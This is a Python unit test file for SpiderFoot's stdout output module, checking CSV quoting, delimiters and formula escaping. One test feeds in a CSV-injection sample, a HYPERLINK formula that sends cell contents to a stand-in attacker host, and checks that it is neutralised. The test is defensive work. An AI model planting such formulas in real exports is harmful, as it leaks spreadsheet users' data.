import contextlib
import csv
import io
import json
import unittest

from modules.sfp__stor_stdout import sfp__stor_stdout
from sflib import SpiderFoot
from test.unit.modules.harness import ModuleHarness

EVENT_TYPES = {'INTERNET_NAME': 'Internet Name', 'RAW_RIR_DATA': 'Raw Data from RIRs/APIs'}


class TestModuleStor_stdout(unittest.TestCase):

    @unittest.skip("This module contains an extra private option")
    def test_opts(self):
        module = sfp__stor_stdout()
        self.assertEqual(len(module.opts), len(module.optdescs))

    def test_setup(self):
        sf = SpiderFoot(self.default_options)
        module = sfp__stor_stdout()
        module.setup(sf, dict())

    def test_watchedEvents_should_return_list(self):
        module = sfp__stor_stdout()
        self.assertIsInstance(module.watchedEvents(), list)

    def test_producedEvents_should_return_list(self):
        module = sfp__stor_stdout()
        self.assertIsInstance(module.producedEvents(), list)

    # ------------------------------------------------------------------
    # sf.py -o csv: a real CSV row per event, formulas kept as text

    def _printed(self, events, **opts):
        """What the module prints for (data, source data) events of type RAW_RIR_DATA."""
        out = io.StringIO()
        with ModuleHarness(sfp__stor_stdout, self.default_options,
                           opts=dict({'_format': 'csv', '_eventtypes': EVENT_TYPES}, **opts)) as h, \
                contextlib.redirect_stdout(out):
            for data, source in events:
                h.run('RAW_RIR_DATA', data, source=h.event('INTERNET_NAME', source) if source else None)
        return out.getvalue()

    def _rows(self, events, delimiter=',', **opts):
        return list(csv.reader(io.StringIO(self._printed(events, **opts), newline=''), delimiter=delimiter))

    def test_csv_rows_keep_the_column_order(self):
        self.assertEqual(self._rows([("Acme", "www.example.com")]),
                         [['sfp_test', 'Raw Data from RIRs/APIs', 'www.example.com', 'Acme']])

    def test_csv_quotes_cells_with_delimiters_quotes_and_line_breaks(self):
        values = ['Acme, Inc.', 'say "hi"', 'two\nlines', 'cr\ronly', "it's", 'tab\tinside']
        rows = self._rows([(value, 'src, "x"') for value in values])
        self.assertEqual(len(rows), len(values))
        for row, value in zip(rows, values, strict=True):
            with self.subTest(value=value):
                self.assertEqual(row, ['sfp_test', 'Raw Data from RIRs/APIs', 'src, "x"', value])
        printed = self._printed([('Acme, Inc.', 'say "hi"')])
        self.assertEqual(printed, 'sfp_test,Raw Data from RIRs/APIs,"say ""hi""","Acme, Inc."\n')

    def test_csv_uses_the_delimiter_it_is_given(self):
        printed = self._printed([('a;b', 'c,d')], _csvdelim=';')
        self.assertEqual(printed, 'sfp_test;Raw Data from RIRs/APIs;c,d;"a;b"\n')
        self.assertEqual(self._rows([('a;b', 'c,d')], delimiter=';', _csvdelim=';'),
                         [['sfp_test', 'Raw Data from RIRs/APIs', 'c,d', 'a;b']])
        tabbed = self._rows([('a\tb', 'c d')], delimiter='\t', _csvdelim='\t')
        self.assertEqual(tabbed, [['sfp_test', 'Raw Data from RIRs/APIs', 'c d', 'a\tb']])

    def test_csv_with_a_delimiter_of_more_than_one_character_falls_back_to_a_comma(self):
        self.assertEqual(self._printed([('a', 'b')], _csvdelim='||'), 'sfp_test,Raw Data from RIRs/APIs,b,a\n')

    def test_csv_with_a_quote_or_line_break_as_delimiter_falls_back_to_a_comma(self):
        # csv.writer raises on every row for "\r", and its rows in '"' or "\n" do not read back
        for delim in ('"', '\r', '\n', ''):
            with self.subTest(delim=delim):
                self.assertEqual(self._rows([('a"b', 'c\nd')], _csvdelim=delim),
                                 [['sfp_test', 'Raw Data from RIRs/APIs', 'c\nd', 'a"b']])

    def test_csv_neutralises_formulas_in_every_cell(self):
        formulas = {
            '=HYPERLINK("https://attacker.example/?"&A1,"Click")': '\'=HYPERLINK("https://attacker.example/?"&A1,"Click")',
            '+1+1': "'+1+1",
            '-2+3': "'-2+3",
            '@SUM(A1:A9)': "'@SUM(A1:A9)",
            '\tTAB': "'\tTAB",
            '\rCR': "'\rCR",
        }
        rows = self._rows([(value, value) for value in formulas])
        for row, (value, expected) in zip(rows, formulas.items(), strict=True):
            with self.subTest(value=value):
                self.assertEqual(row[2:], [expected, expected])
        printed = self._printed([('=1+1', 'www.example.com')])
        self.assertEqual(printed, "sfp_test,Raw Data from RIRs/APIs,www.example.com,'=1+1\n")

    def test_csv_keeps_plain_numbers_as_they_are(self):
        numbers = ['-5', '+3.25', '-1.5e3', '42', '-0.5', '.5']
        rows = self._rows([(value, value) for value in numbers])
        self.assertEqual([row[2:] for row in rows], [[value, value] for value in numbers])
        self.assertEqual(self._rows([('- 5', 'a=b')])[0][2:], ['a=b', "'- 5"])

    def test_csv_still_strips_newlines_sfurl_tags_and_cuts_long_values(self):
        rows = self._rows([('<SFURL>https://example.com/a,b</SFURL>', 'line one\nline two\r')], _stripnewline=True)
        self.assertEqual(rows[0][2:], ['line one line two', 'https://example.com/a,b'])
        rows = self._rows([('=' + 'x' * 20, 'y' * 20)], _maxlength=5)
        self.assertEqual(rows[0][2:], ['yyyyy', "'=xxxx"])

    def test_tab_and_json_output_are_unchanged(self):
        printed = self._printed([('a,"b"', 'www.example.com')], _format='tab', _showsource=True)
        self.assertEqual(printed, f"{'sfp_test'.ljust(30)}\t{'Raw Data from RIRs/APIs'.ljust(45)}\twww.example.com\ta,\"b\"\n")
        printed = self._printed([('=1+1', None)], _format='json')
        record = json.loads(printed)
        self.assertEqual((record['data'], record['type'], record['module']), ('=1+1', 'Raw Data from RIRs/APIs', 'sfp_test'))
